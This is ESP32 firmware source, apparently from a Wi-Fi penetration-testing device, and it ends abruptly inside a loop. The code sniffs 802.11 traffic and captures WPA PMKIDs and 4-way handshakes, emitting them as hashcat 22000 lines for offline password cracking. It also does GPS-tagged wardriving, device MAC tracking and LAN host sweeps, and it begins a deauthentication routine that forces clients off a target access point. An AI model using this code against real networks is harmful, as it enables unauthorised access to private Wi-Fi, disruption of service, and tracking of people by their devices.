#include "wifi_recon.h"
#include "config.h"
#include "gps.h"
#include "settings.h"

#include <WiFi.h>
#include <WiFiClient.h>
#include <WiFiUdp.h>
#include <esp_wifi.h>
#include <lwip/etharp.h>
#include <lwip/netif.h>
#include <string.h>

namespace {
struct ApEntry {
  String ssid;
  uint8_t bssid[6];
  int32_t rssi;
  uint8_t channel;
  wifi_auth_mode_t encType;
};

struct StaEntry {
  uint8_t mac[6];
  int32_t rssi;
};

ApEntry apList[WIFI_SCAN_MAX_RESULTS];
int apCount = 0;
int selectedApIndex = -1;

StaEntry staList[WIFI_STA_SCAN_MAX_RESULTS];
int staCount = 0;
int selectedStaIndex = -1;

enum class PromiscMode {
  NONE, STA_SNIFF, SIGMON, PACKETCOUNT,
  SNIFF_BEACON, SNIFF_DEAUTH, SNIFF_PROBE, SNIFF_RAW, SNIFF_MULTISSID, SNIFF_PMKID, SNIFF_SAE,
  CAPTURE, MACTRACK
};
volatile PromiscMode promiscMode = PromiscMode::NONE;
volatile uint32_t promiscCounter = 0;
uint8_t sigmonTargetBssid[6];
volatile bool pmkidFound = false;

String multiSsidSeen[WIFI_SNIFF_MULTISSID_SSID_MAX];
int multiSsidCount = 0;

char macTrackList[WIFI_MACTRACK_MAX_MACS][18];
volatile int macTrackCount = 0;

uint8_t factoryStaMac[6];
bool factoryMacCaptured = false;

String macToString(const uint8_t* mac) {
  char buf[18];
  snprintf(buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X",
           mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
  return String(buf);
}

// --- #10: route live promiscuous-callback output to the transport that issued the sniff ---
// The IRAM promiscuousCallback (and pmkidPrintHex) emit through the `Serial` macro, which is
// redirected to g_pout inside those two functions. g_pout writes straight to the physical
// Serial by default, so the UART/Flipper host path is byte-identical to before. While a
// command issued over a NON-Serial transport (the FoxLAB web UI's WebSocket) is running, that
// command sets g_pSinkToRing and g_pout instead pushes bytes into a lock-free single-producer
// (callback) / single-consumer (command loop) ring; the command loop drains it to its own
// `out`. The callback never touches the WebSocket/lwip directly - unsafe from the driver
// context. Ring overflow drops bytes rather than ever blocking the WiFi driver.
static Print* const g_physSerial = &Serial;
#define FOX_PROMISC_RING 8192
static char g_promiscRing[FOX_PROMISC_RING];
static volatile uint16_t g_promiscRingHead = 0;
static volatile uint16_t g_promiscRingTail = 0;
static volatile bool g_pSinkToRing = false;

static void promiscRingPut(uint8_t c) {
  uint16_t next = (uint16_t)((g_promiscRingHead + 1) % FOX_PROMISC_RING);
  if (next == g_promiscRingTail) return;
  g_promiscRing[g_promiscRingHead] = (char)c;
  g_promiscRingHead = next;
}

static void promiscRingDrain(Print& dst) {
  while (g_promiscRingTail != g_promiscRingHead) {
    dst.write((uint8_t)g_promiscRing[g_promiscRingTail]);
    g_promiscRingTail = (uint16_t)((g_promiscRingTail + 1) % FOX_PROMISC_RING);
  }
}

class FoxPromiscSink : public Print {
 public:
  size_t write(uint8_t c) override {
    if (g_pSinkToRing) promiscRingPut(c);
    else Serial.write(c);
    return 1;
  }
  size_t write(const uint8_t* b, size_t n) override {
    for (size_t i = 0; i < n; i++) write(b[i]);
    return n;
  }
};
static FoxPromiscSink g_pout;

void pmkidPrintHex(const uint8_t* d, int n) {
#pragma push_macro("Serial")
#undef Serial
#define Serial g_pout
  static const char hx[] = "0123456789abcdef";
  for (int i = 0; i < n; i++) {
    Serial.write(hx[(d[i] >> 4) & 0x0F]);
    Serial.write(hx[d[i] & 0x0F]);
  }
#undef Serial
#pragma pop_macro("Serial")
}

bool macEqual(const uint8_t* a, const uint8_t* b);

struct PmkM1Entry {
  uint8_t sta[6];
  uint8_t anonce[32];
  uint8_t replay[8];
  bool valid;
};
#define WIFI_M1_CACHE 8
PmkM1Entry m1cache[WIFI_M1_CACHE];
int m1cacheNext = 0;

void pmkidResetCache() {
  for (int i = 0; i < WIFI_M1_CACHE; i++) m1cache[i].valid = false;
  m1cacheNext = 0;
}

void pmkidCacheM1(const uint8_t* sta, const uint8_t* anonce, const uint8_t* replay) {
  int slot = -1;
  for (int i = 0; i < WIFI_M1_CACHE; i++)
    if (m1cache[i].valid && macEqual(m1cache[i].sta, sta)) { slot = i; break; }
  if (slot < 0)
    for (int i = 0; i < WIFI_M1_CACHE; i++)
      if (!m1cache[i].valid) { slot = i; break; }
  if (slot < 0) slot = (m1cacheNext++) % WIFI_M1_CACHE;
  memcpy(m1cache[slot].sta, sta, 6);
  memcpy(m1cache[slot].anonce, anonce, 32);
  memcpy(m1cache[slot].replay, replay, 8);
  m1cache[slot].valid = true;
}

int pmkidResolveApIdx(const uint8_t* ap) {
  for (int a = 0; a < apCount; a++) if (macEqual(apList[a].bssid, ap)) return a;
  return -1;
}

// Flash (NOT IRAM): keep this out of the IRAM_ATTR promiscuousCallback below.
// The full EAPOL/handshake parse is ~1.6KB of code; inlining it in the callback
// overflowed iram0_0_seg on the Classic ESP32 (2026-12-04). Safe to call from
// the callback - it runs in WiFi-task context where the flash cache is live.
//
// Emits WPA*01 (hashcat-22000 PMKID) when an AP's M1 carries an RSN PMKID KDE.
// Many consumer APs (e.g. Belong086D88) send M1 with no key data / no PMKID, so
// each M1's ANonce is cached and paired with the client's M2 (matched by STA +
// replay counter) to emit the full 4-way-handshake line WPA*02 - same -m 22000
// crack. ToDS/FromDS bits pick the AP vs STA address; a 4-way handshake carries
// both frame directions (confirmed against a live Belong086D88 capture).
void pmkidHandleFrame(const uint8_t* payload, int len) {
  if (len < 24) return;
  uint8_t fc0 = payload[0];
  if ((fc0 & 0x0C) != 0x08) return;
  uint8_t fc1 = payload[1];
  bool toDs = fc1 & 0x01;
  bool fromDs = fc1 & 0x02;
  const uint8_t* ap;
  const uint8_t* sta;
  if (fromDs && !toDs) { ap = payload + 10; sta = payload + 4; }
  else if (toDs && !fromDs) { ap = payload + 4; sta = payload + 10; }
  else { ap = payload + 16; sta = payload + 10; }
  int offsets[2] = {24, 26};
  for (int oi = 0; oi < 2; oi++) {
    int hdrLen = offsets[oi];
    if (hdrLen + 8 > len) continue;
    const uint8_t* llc = payload + hdrLen;
    if (!(llc[0] == 0xAA && llc[1] == 0xAA && llc[2] == 0x03)) continue;
    if (((uint16_t)((llc[6] << 8) | llc[7])) != 0x888E) continue;
    const uint8_t* x = payload + hdrLen + 8;
    int xlen = len - (hdrLen + 8);
    if (xlen < 99) return;
    if (x[1] != 0x03) return;
    uint16_t ki = (uint16_t)((x[5] << 8) | x[6]);
    bool ack = ki & 0x0080;
    bool mic = ki & 0x0100;
    bool sec = ki & 0x0200;
    const uint8_t* replay = x + 9;
    const uint8_t* nonce = x + 17;
    int blen = (int)((x[2] << 8) | x[3]);

    if (ack && !mic) {
      int kdLen = (int)((x[97] << 8) | x[98]);
      if (kdLen > 0 && 99 + kdLen <= xlen) {
        const uint8_t* kd = x + 99;
        int i = 0;
        while (i + 2 <= kdLen) {
          int klen = kd[i + 1];
          if (kd[i] == 0xDD && klen >= 20 && i + 2 + klen <= kdLen &&
              kd[i + 2] == 0x00 && kd[i + 3] == 0x0F && kd[i + 4] == 0xAC && kd[i + 5] == 0x04) {
            const uint8_t* pmkid = kd + i + 6;
            int apIdx = pmkidResolveApIdx(ap);
            Serial.print("PMKID:FOUND bssid:"); Serial.println(macToString(ap));
            if (apIdx < 0 || apList[apIdx].ssid.length() == 0) {
              Serial.println("PMKID:ssid_unknown (hidden or not in last scan - run WIFISCANAP, then retry)");
              pmkidFound = true;
              return;
            }
            String essid = apList[apIdx].ssid;
            Serial.print("WPA*01*");
            pmkidPrintHex(pmkid, 16); Serial.write('*');
            pmkidPrintHex(ap, 6); Serial.write('*');
            pmkidPrintHex(sta, 6); Serial.write('*');
            pmkidPrintHex((const uint8_t*)essid.c_str(), essid.length());
            Serial.println();
            pmkidFound = true;
            return;
          }
          i += 2 + klen;
        }
      }
      pmkidCacheM1(sta, nonce, replay);
      return;
    }

    if (mic && !ack && !sec) {
      int slot = -1;
      for (int i = 0; i < WIFI_M1_CACHE; i++)
        if (m1cache[i].valid && macEqual(m1cache[i].sta, sta) &&
            memcmp(m1cache[i].replay, replay, 8) == 0) { slot = i; break; }
      if (slot < 0)
        for (int i = 0; i < WIFI_M1_CACHE; i++)
          if (m1cache[i].valid && macEqual(m1cache[i].sta, sta)) { slot = i; break; }
      if (slot < 0) return;
      int eapolLen = 4 + blen;
      if (eapolLen < 99 || eapolLen > xlen) return;
      int apIdx = pmkidResolveApIdx(ap);
      Serial.print("HANDSHAKE:FOUND bssid:"); Serial.println(macToString(ap));
      if (apIdx < 0 || apList[apIdx].ssid.length() == 0) {
        Serial.println("HANDSHAKE:ssid_unknown (hidden or not in last scan - run WIFISCANAP, then retry)");
        pmkidFound = true;
        return;
      }
      String essid = apList[apIdx].ssid;
      Serial.print("WPA*02*");
      pmkidPrintHex(x + 81, 16); Serial.write('*');
      pmkidPrintHex(ap, 6); Serial.write('*');
      pmkidPrintHex(sta, 6); Serial.write('*');
      pmkidPrintHex((const uint8_t*)essid.c_str(), essid.length()); Serial.write('*');
      pmkidPrintHex(m1cache[slot].anonce, 32); Serial.write('*');
      for (int i = 0; i < eapolLen; i++) {
        uint8_t v = (i >= 81 && i < 97) ? 0x00 : x[i];
        pmkidPrintHex(&v, 1);
      }
      Serial.print("*00");
      Serial.println();
      pmkidFound = true;
      return;
    }
    return;
  }
}

bool macEqual(const uint8_t* a, const uint8_t* b) {
  for (int i = 0; i < 6; i++) if (a[i] != b[i]) return false;
  return true;
}

bool macFromString(const String& s, uint8_t out[6]) {
  unsigned int values[6];
  if (sscanf(s.c_str(), "%x:%x:%x:%x:%x:%x",
             &values[0], &values[1], &values[2], &values[3], &values[4], &values[5]) != 6) {
    return false;
  }
  for (int i = 0; i < 6; i++) out[i] = (uint8_t)values[i];
  return true;
}

void randomLocalMac(uint8_t out[6]) {
  for (int i = 0; i < 6; i++) out[i] = (uint8_t)random(0, 256);
  out[0] = (uint8_t)((out[0] & 0xFC) | 0x02);
}

void captureFactoryMacIfNeeded() {
  if (!factoryMacCaptured) {
    esp_wifi_get_mac(WIFI_IF_STA, factoryStaMac);
    factoryMacCaptured = true;
  }
}

const char* encTypeLabel(wifi_auth_mode_t enc) {
  switch (enc) {
    case WIFI_AUTH_OPEN: return "OPEN";
    case WIFI_AUTH_WEP: return "WEP";
    case WIFI_AUTH_WPA_PSK: return "WPA";
    case WIFI_AUTH_WPA2_PSK: return "WPA2";
    case WIFI_AUTH_WPA_WPA2_PSK: return "WPA/WPA2";
    case WIFI_AUTH_WPA2_ENTERPRISE: return "WPA2-ENT";
    case WIFI_AUTH_WPA3_PSK: return "WPA3";
    case WIFI_AUTH_WPA2_WPA3_PSK: return "WPA2/WPA3";
    default: return "UNKNOWN";
  }
}

void printApEntry(int index, Print& out = Serial) {
#pragma push_macro("Serial")
#undef Serial
#define Serial out
  if (index < 0 || index >= apCount) return;
  const ApEntry& e = apList[index];
  Serial.print("AP:"); Serial.print(index);
  Serial.print(" ssid:\""); Serial.print(e.ssid);
  Serial.print("\" bssid:"); Serial.print(macToString(e.bssid));
  Serial.print(" ch:"); Serial.print(e.channel);
  Serial.print(" rssi:"); Serial.print(e.rssi);
  Serial.print(" enc:"); Serial.println(encTypeLabel(e.encType));
#undef Serial
#pragma pop_macro("Serial")
}

void printStaEntry(int index, Print& out = Serial) {
#pragma push_macro("Serial")
#undef Serial
#define Serial out
  if (index < 0 || index >= staCount) return;
  const StaEntry& e = staList[index];
  Serial.print("STA:"); Serial.print(index);
  Serial.print(" mac:"); Serial.print(macToString(e.mac));
  Serial.print(" rssi:"); Serial.println(e.rssi);
#undef Serial
#pragma pop_macro("Serial")
}

// Extracts the SSID information element starting at `ieOffset` in an 802.11
// frame body. Returns "" if the frame is too short, the tag at that offset
// isn't 0x00 (SSID), or the declared length doesn't fit - same technique
// SNIFF_MULTISSID already uses below, factored out so BEACON/PROBE can share it.
String extractSsid(const uint8_t* payload, int len, int ieOffset) {
  if (ieOffset + 2 > len) return String();
  if (payload[ieOffset] != 0x00) return String();
  uint8_t ssidLen = payload[ieOffset + 1];
  if (ssidLen > 32 || ieOffset + 2 + ssidLen > len) return String();
  char ssidBuf[33];
  memcpy(ssidBuf, payload + ieOffset + 2, ssidLen);
  ssidBuf[ssidLen] = 0;
  return String(ssidBuf);
}

// NOT SINK-REDIRECTED: this is the WiFi driver's own promiscuous-mode
// RX callback (IRAM_ATTR - runs in the driver's own context, not on any
// handleCommand() call stack). Its live per-packet output (BEACON:,
// DEAUTH:/DISASSOC:, PROBEREQ:/PROBERESP:, RAW:, MULTISSID:, PMKID:,
// SAE:, PCAPPKT:/PCAPDATA:/PCAPEND) stays hardcoded to the physical
// Serial and is not reachable from the WiFi dispatch tables tasks
// #10/#11 build - only the DONE/COUNT:/PCAPDONE: summaries the calling
// handleCommand()/run*() function prints once scanning stops go through
// `out`. WIFIMACTRACK is the one exception that looks similar but isn't:
// runMacTrack() polls macTrackList itself and prints MACTRACK: lines from
// its own synchronous loop, not from this callback, so those ARE
// redirected.
void IRAM_ATTR promiscuousCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
#pragma push_macro("Serial")
#undef Serial
#define Serial g_pout
  auto* pkt = (wifi_promiscuous_pkt_t*)buf;
  const uint8_t* payload = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  int rssi = pkt->rx_ctrl.rssi;
  int channel = pkt->rx_ctrl.channel;

  switch (promiscMode) {
    case PromiscMode::PACKETCOUNT:
      promiscCounter++;
      return;

    case PromiscMode::STA_SNIFF: {
      if (len < 24) return;
      if (payload[0] != 0x40) return;
      const uint8_t* srcMac = payload + 10;
      for (int i = 0; i < staCount; i++) {
        if (macEqual(staList[i].mac, srcMac)) { staList[i].rssi = rssi; return; }
      }
      if (staCount < WIFI_STA_SCAN_MAX_RESULTS) {
        memcpy(staList[staCount].mac, srcMac, 6);
        staList[staCount].rssi = rssi;
        staCount++;
      }
      return;
    }

    case PromiscMode::SIGMON: {
      if (len < 24) return;
      uint8_t frameType = payload[0] & 0xFC;
      if ((frameType & 0x0C) != 0x00) return;
      const uint8_t* bssid = payload + 16;
      if (macEqual(bssid, sigmonTargetBssid)) {
        Serial.print("RSSI:"); Serial.println(rssi);
      }
      return;
    }

    case PromiscMode::SNIFF_BEACON: {
      if (len < 24) return;
      if (payload[0] != 0x80) return;
      const uint8_t* bssid = payload + 16;
      Serial.print("BEACON:"); Serial.print(macToString(bssid));
      Serial.print(" ch:"); Serial.print(channel);
      Serial.print(" rssi:"); Serial.print(rssi);
      // IEs start after the 24-byte MAC header + 12-byte fixed params block
      // (timestamp 8 + beacon interval 2 + capability 2) - SSID is normally
      // the first IE.
      Serial.print(" ssid:\""); Serial.print(extractSsid(payload, len, 36)); Serial.println("\"");
      return;
    }

    case PromiscMode::SNIFF_DEAUTH: {
      if (len < 24) return;
      uint8_t fc0 = payload[0];
      if (fc0 != 0xC0 && fc0 != 0xA0) return;
      const uint8_t* src = payload + 10;
      const uint8_t* dst = payload + 4;
      Serial.print(fc0 == 0xC0 ? "DEAUTH:" : "DISASSOC:");
      Serial.print(macToString(src)); Serial.print("->"); Serial.println(macToString(dst));
      return;
    }

    case PromiscMode::SNIFF_PROBE: {
      if (len < 24) return;
      if (payload[0] != 0x40 && payload[0] != 0x50) return;
      const uint8_t* src = payload + 10;
      bool isReq = (payload[0] == 0x40);
      Serial.print(isReq ? "PROBEREQ:" : "PROBERESP:");
      Serial.print(macToString(src));
      Serial.print(" ch:"); Serial.print(channel);
      Serial.print(" rssi:"); Serial.print(rssi);
      // Probe REQUESTS have no fixed-params block - IEs start right after the
      // 24-byte MAC header. Probe RESPONSES carry the same timestamp/interval/
      // capability block as beacons, so their IEs start at the same offset 36.
      Serial.print(" ssid:\""); Serial.print(extractSsid(payload, len, isReq ? 24 : 36)); Serial.println("\"");
      return;
    }

    case PromiscMode::SNIFF_RAW: {
      if (len < 24) return;
      // Source MAC (offset 10) is common to data/mgmt frames sharing the
      // standard 24-byte header - control frames (ACK etc.) are shorter and
      // this field isn't meaningful for them, but RAW mode already accepts
      // any frame type so a best-effort MAC beats none for the common case.
      Serial.print("RAW:len:"); Serial.print(len);
      Serial.print(" ch:"); Serial.print(channel);
      Serial.print(" rssi:"); Serial.print(rssi);
      Serial.print(" mac:"); Serial.println(macToString(payload + 10));
      return;
    }

    case PromiscMode::SNIFF_MULTISSID: {
      if (len < 38) return;
      if (payload[0] != 0x80) return;
      int idx = 36;
      if (payload[idx] != 0x00) return;
      uint8_t ssidLen = payload[idx + 1];
      if (ssidLen > 32 || idx + 2 + ssidLen > len) return;
      char ssidBuf[33];
      memcpy(ssidBuf, payload + idx + 2, ssidLen);
      ssidBuf[ssidLen] = 0;
      String ssid(ssidBuf);
      for (int i = 0; i < multiSsidCount; i++) { if (multiSsidSeen[i] == ssid) return; }
      if (multiSsidCount < WIFI_SNIFF_MULTISSID_SSID_MAX) {
        multiSsidSeen[multiSsidCount++] = ssid;
        Serial.print("MULTISSID:"); Serial.print(multiSsidCount);
        Serial.print(" newssid:"); Serial.println(ssid);
        if (multiSsidCount >= WIFI_SNIFF_MULTISSID_THRESHOLD) Serial.println("MULTISSID:FLOODLIKELY");
      }
      return;
    }

    case PromiscMode::SNIFF_PMKID:
      pmkidHandleFrame(payload, len);
      return;

    case PromiscMode::SNIFF_SAE: {
      if (len < 26) return;
      if (payload[0] != 0xB0) return;
      uint16_t authAlg = (uint16_t)(payload[24] | (payload[25] << 8));
      if (authAlg != 3) return;
      const uint8_t* src = payload + 10;
      Serial.print("SAE:commit_from:"); Serial.println(macToString(src));
      return;
    }

    case PromiscMode::CAPTURE: {
      if (len < 4) return;
      if (promiscCounter >= (uint32_t)WIFI_PCAP_MAX_FRAMES) return;
      promiscCounter++;
      int origLen = len;
      int capLen = origLen < WIFI_PCAP_SNAPLEN ? origLen : WIFI_PCAP_SNAPLEN;
      Serial.print("PCAPPKT:"); Serial.print(capLen); Serial.print(":"); Serial.print(origLen);
      Serial.print(":"); Serial.println(millis());
      for (int off = 0; off < capLen; off += WIFI_PCAP_CHUNK_BYTES) {
        int chunkLen = capLen - off;
        if (chunkLen > WIFI_PCAP_CHUNK_BYTES) chunkLen = WIFI_PCAP_CHUNK_BYTES;
        Serial.print("PCAPDATA:");
        for (int i = 0; i < chunkLen; i++) {
          if (payload[off + i] < 0x10) Serial.print('0');
          Serial.print(payload[off + i], HEX);
        }
        Serial.println();
      }
      Serial.println("PCAPEND");
      return;
    }

    case PromiscMode::MACTRACK: {
      if (len < 10) return;
      if ((payload[0] & 0x0C) == 0x04) return;
      const uint8_t* src = payload + 10;
      if (src[0] & 0x01) return;
      int n = macTrackCount;
      for (int i = 0; i < n; i++) {
        const char* entry = macTrackList[i];
        bool match = true;
        for (int b = 0; b < 6 && match; b++) {
          uint8_t hi = (src[b] >> 4) & 0x0F;
          uint8_t lo = src[b] & 0x0F;
          int entryOffset = b * 3;
          char ehi = (hi < 10) ? ('0' + hi) : ('A' + hi - 10);
          char elo = (lo < 10) ? ('0' + lo) : ('A' + lo - 10);
          if (entry[entryOffset] != ehi || entry[entryOffset + 1] != elo) match = false;
        }
        if (match) return;
      }
      if (n >= WIFI_MACTRACK_MAX_MACS) return;
      snprintf(macTrackList[n], 18, "%02X:%02X:%02X:%02X:%02X:%02X",
               src[0], src[1], src[2], src[3], src[4], src[5]);
      macTrackCount = n + 1;
      return;
    }

    default: return;
  }
#undef Serial
#pragma pop_macro("Serial")
}

void stopPromiscuous() {
  esp_wifi_set_promiscuous(false);
  promiscMode = PromiscMode::NONE;
}

void startPromiscuous(PromiscMode mode) {
  promiscMode = mode;
  if (mode == PromiscMode::SNIFF_PMKID) pmkidResetCache();
  esp_wifi_set_promiscuous_rx_cb(&promiscuousCallback);
  wifi_promiscuous_filter_t pfilter = {};
  pfilter.filter_mask = WIFI_PROMIS_FILTER_MASK_ALL;
  esp_wifi_set_promiscuous_filter(&pfilter);
  esp_wifi_set_promiscuous(true);
}

void scanAp(Print& out = Serial) {
#pragma push_macro("Serial")
#undef Serial
#define Serial out
  int found = WiFi.scanNetworks(false, true);
  selectedApIndex = -1;
  if (found < 0) {
    apCount = 0;
    Serial.print("SCANERROR:"); Serial.println(found);
    Serial.println("SCANDONE");
    return;
  }
  if (found == 0) { apCount = 0; Serial.println("SCANDONE"); return; }
  int limit = min(found, WIFI_SCAN_MAX_RESULTS);
  apCount = limit;
  for (int i = 0; i < limit; i++) {
    apList[i].ssid = WiFi.SSID(i);
    memcpy(apList[i].bssid, WiFi.BSSID(i), 6);
    apList[i].rssi = WiFi.RSSI(i);
    apList[i].channel = WiFi.channel(i);
    apList[i].encType = WiFi.encryptionType(i);
    printApEntry(i, out);
  }
  WiFi.scanDelete();
  Serial.println("SCANDONE");
#undef Serial
#pragma pop_macro("Serial")
}

void scanSta(Print& out = Serial) {
#pragma push_macro("Serial")
#undef Serial
#define Serial out
  staCount = 0;
  selectedStaIndex = -1;
  startPromiscuous(PromiscMode::STA_SNIFF);
  unsigned long start = millis();
  while (millis() - start < (unsigned long)WIFI_STA_SNIFF_SECONDS * 1000UL) delay(10);
  stopPromiscuous();
  for (int i = 0; i < staCount; i++) printStaEntry(i, out);
  Serial.println("SCANDONE");
#undef Serial
#pragma pop_macro("Serial")
}

bool runSniff(const String& modeStr, int seconds, Print& out = Serial) {
#pragma push_macro("Serial")
#undef Serial
#define Serial out
  PromiscMode m;
  if (modeStr == "BEACON") m = PromiscMode::SNIFF_BEACON;
  else if (modeStr == "DEAUTH") m = PromiscMode::SNIFF_DEAUTH;
  else if (modeStr == "PROBE") m = PromiscMode::SNIFF_PROBE;
  else if (modeStr == "RAW") m = PromiscMode::SNIFF_RAW;
  else if (modeStr == "MULTISSID") m = PromiscMode::SNIFF_MULTISSID;
  else if (modeStr == "PMKID") m = PromiscMode::SNIFF_PMKID;
  else if (modeStr == "SAE") m = PromiscMode::SNIFF_SAE;
  else return false;
  if (m == PromiscMode::SNIFF_MULTISSID) multiSsidCount = 0;
  g_pSinkToRing = (&out != g_physSerial);
  startPromiscuous(m);
  unsigned long start = millis();
  while (millis() - start < (unsigned long)seconds * 1000UL) { promiscRingDrain(out); delay(10); }
  stopPromiscuous();
  promiscRingDrain(out);
  g_pSinkToRing = false;
  Serial.println("SNIFFDONE");
  return true;
#undef Serial
#pragma pop_macro("Serial")
}

void runWardrive(Print& out = Serial) {
#pragma push_macro("Serial")
#undef Serial
#define Serial out
  int found = WiFi.scanNetworks(false, true);
  if (found < 0) {
    Serial.print("SCANERROR:"); Serial.println(found);
    Serial.println("WARDRIVEDONE");
    return;
  }
  if (found == 0) { Serial.println("WARDRIVEDONE"); return; }
  int limit = min(found, WIFI_WARDRIVE_MAX_RESULTS);
  for (int i = 0; i < limit; i++) {
    double lat, lon;
    bool fixed = FoxGps::getFix(&lat, &lon);
    Serial.print("WARDRIVE:ssid:\""); Serial.print(WiFi.SSID(i));
    Serial.print("\" bssid:"); Serial.print(macToString(WiFi.BSSID(i)));
    Serial.print(" ch:"); Serial.print(WiFi.channel(i));
    Serial.print(" rssi:"); Serial.print(WiFi.RSSI(i));
    Serial.print(" enc:"); Serial.print(encTypeLabel(WiFi.encryptionType(i)));
    Serial.print(" pos:");
    if (fixed) { Serial.print(lat, 6); Serial.print(","); Serial.println(lon, 6); }
    else Serial.println("NOFIX");
  }
  WiFi.scanDelete();
  Serial.println("WARDRIVEDONE");
#undef Serial
#pragma pop_macro("Serial")
}

void runPcapCapture(Print& out = Serial) {
#pragma push_macro("Serial")
#undef Serial
#define Serial out
  promiscCounter = 0;
  startPromiscuous(PromiscMode::CAPTURE);
  unsigned long start = millis();
  unsigned long lastHop = start;
  uint8_t channel = 1;
  esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
  while (millis() - start < (unsigned long)WIFI_PCAP_SECONDS * 1000UL &&
         promiscCounter < (uint32_t)WIFI_PCAP_MAX_FRAMES) {
    if (millis() - lastHop >= (unsigned long)WIFI_PCAP_CHANNEL_HOP_MS) {
      channel = (channel % 11) + 1;
      esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
      lastHop = millis();
    }
    delay(10);
  }
  stopPromiscuous();
  Serial.print("PCAPDONE:"); Serial.println(promiscCounter);
#undef Serial
#pragma pop_macro("Serial")
}

void runPingScan(Print& out = Serial) {
#pragma push_macro("Serial")
#undef Serial
#define Serial out
  if (WiFi.status() != WL_CONNECTED) { Serial.println("ERROR:NOWIFI"); return; }
  uint32_t localIp   = (uint32_t)WiFi.localIP();
  uint32_t mask      = (uint32_t)WiFi.subnetMask();
  uint32_t network   = localIp & mask;
  uint32_t broadcast = network | ~mask;
  int found = 0;
  for (uint32_t host = network + 1; host < broadcast; host++) {
    if (host == localIp) continue;
    IPAddress target(host);
    WiFiClient c;
    bool up = c.connect(target, 80, WIFI_PINGSCAN_TIMEOUT_MS);
    if (!up) { c.stop(); up = c.connect(target, 443, WIFI_PINGSCAN_TIMEOUT_MS); }
    if (up) {
      Serial.print("PINGUP:"); Serial.println(target.toString());
      found++;
      c.stop();
    }
    if (found >= WIFI_PINGSCAN_MAX_HOSTS) break;
    delay(1);
  }
  Serial.print("PINGSCANDONE:"); Serial.println(found);
#undef Serial
#pragma pop_macro("Serial")
}

void runArpScan(Print& out = Serial) {
#pragma push_macro("Serial")
#undef Serial
#define Serial out
  if (WiFi.status() != WL_CONNECTED) { Serial.println("ERROR:NOWIFI"); return; }
  uint32_t localIp   = (uint32_t)WiFi.localIP();
  uint32_t mask      = (uint32_t)WiFi.subnetMask();
  uint32_t network   = localIp & mask;
  uint32_t broadcast = network | ~mask;
  WiFiUDP udp;
  int probed = 0;
  uint8_t probe = 0;
  for (uint32_t host = network + 1; host < broadcast && probed < WIFI_ARPSCAN_MAX_HOSTS; host++) {
    if (host == localIp) continue;
    IPAddress target(host);
    udp.beginPacket(target, 9);
    udp.write(probe);
    udp.endPacket();
    probed++;
    delay(WIFI_ARPSCAN_PROBE_DELAY_MS);
  }
  delay(WIFI_ARPSCAN_WAIT_MS);
  struct netif* nif = netif_default;
  int found = 0;
  if (nif) {
    for (int i = 0; i < 256; i++) {
      ip4_addr_t* ipPtr = nullptr;
      struct eth_addr* ethPtr = nullptr;
      struct netif* entryNif = nif;
      int8_t res = etharp_get_entry(i, &ipPtr, &entryNif, &ethPtr);
      if (res < 0) break;
      if (res == 0) continue;
      if (!ipPtr || !ethPtr) continue;
      char ipBuf[16];
      ip4addr_ntoa_r(ipPtr, ipBuf, sizeof(ipBuf));
      Serial.print("ARP:"); Serial.print(ipBuf);
      Serial.printf(" mac:%02X:%02X:%02X:%02X:%02X:%02X\n",
                    ethPtr->addr[0], ethPtr->addr[1], ethPtr->addr[2],
                    ethPtr->addr[3], ethPtr->addr[4], ethPtr->addr[5]);
      found++;
    }
  }
  Serial.print("ARPDONE:"); Serial.println(found);
#undef Serial
#pragma pop_macro("Serial")
}

void runMacTrack(Print& out = Serial) {
#pragma push_macro("Serial")
#undef Serial
#define Serial out
  macTrackCount = 0;
  startPromiscuous(PromiscMode::MACTRACK);
  uint8_t channel = 1;
  esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
  unsigned long start = millis();
  unsigned long lastHop = start;
  int lastReported = 0;
  while (millis() - start < (unsigned long)WIFI_MACTRACK_SECONDS * 1000UL) {
    if (millis() - lastHop >= (unsigned long)WIFI_PCAP_CHANNEL_HOP_MS) {
      channel = (channel % 11) + 1;
      esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
      lastHop = millis();
    }
    int n = macTrackCount;
    while (lastReported < n) {
      Serial.print("MACTRACK:"); Serial.println(macTrackList[lastReported]);
      lastReported++;
    }
    delay(20);
  }
  stopPromiscuous();
  int n = macTrackCount;
  while (lastReported < n) {
    Serial.print("MACTRACK:"); Serial.println(macTrackList[lastReported]);
    lastReported++;
  }
  Serial.print("MACTRACKDONE:"); Serial.println(macTrackCount);
#undef Serial
#pragma pop_macro("Serial")
}
}

namespace FoxWifiRecon {
void begin() {
  WiFi.persistent(false);
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  WiFi.setSleep(false);
  WiFi.setTxPower(FOX_WIFI_TX_POWER);
}

bool getSelectedAp(uint8_t bssidOut[6], uint8_t* channelOut, String* ssidOut) {
  if (selectedApIndex < 0 || selectedApIndex >= apCount) return false;
  memcpy(bssidOut, apList[selectedApIndex].bssid, 6);
  *channelOut = apList[selectedApIndex].channel;
  *ssidOut = apList[selectedApIndex].ssid;
  return true;
}

bool getSelectedSta(uint8_t macOut[6]) {
  if (selectedStaIndex < 0 || selectedStaIndex >= staCount) return false;
  memcpy(macOut, staList[selectedStaIndex].mac, 6);
  return true;
}

int scriptScanApCount() {
  scanAp();
  return apCount;
}

void runPmkid(Print& out, int seconds) {
#pragma push_macro("Serial")
#undef Serial
#define Serial out
  uint8_t bssid[6]; uint8_t channel; String ssid;
  if (!getSelectedAp(bssid, &channel, &ssid)) {
    Serial.println("ERROR:NOAPSELECTED");
  } else {
    (void)ssid;
    pmkidFound = false;
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    g_pSinkToRing = (&out != g_physSerial);
    startPromiscuous(PromiscMode::SNIFF_PMKID);
#ifdef FOX_ENABLE_RAW_TX
    Serial.println("PMKID:LISTENING deauth-bumping this AP's clients in short bursts (also try toggling a client's WiFi)");
    const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    uint8_t deauth[26]; uint16_t seq = 0;
    unsigned long start = millis(); unsigned long lastBurst = 0;
    while (millis() - start < (unsigned long)seconds * 1000UL) {
      if (pmkidFound) break;
      promiscRingDrain(out);
